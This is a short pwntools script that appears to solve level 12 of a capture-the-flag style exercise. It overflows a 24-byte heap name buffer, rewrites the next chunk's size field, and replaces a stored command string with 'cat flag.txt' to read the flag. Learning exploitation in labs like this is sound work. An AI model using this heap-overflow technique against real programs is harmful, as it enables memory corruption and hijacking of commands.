"""12 Heap overflow: name (24 bytes, 0x20 chunk) is followed by the cmd chunk. Overflow across the
8-byte size field of the next chunk and replace the command string."""
from common import start, step, show, done, find_flag
from pwn import p64

_, io = start("12")
leak = io.recvline().decode().strip()
show("program says", leak)
step("Layout: name[0..23] | next chunk size field (0x21 = 0x20 | PREV_INUSE) | cmd data")
payload = b"A" * 24 + p64(0x21) + b"cat flag.txt\x00"
io.sendafter(b"name: ", payload)
out = io.recvall(timeout=3)
show("output", out)
done(find_flag(out))
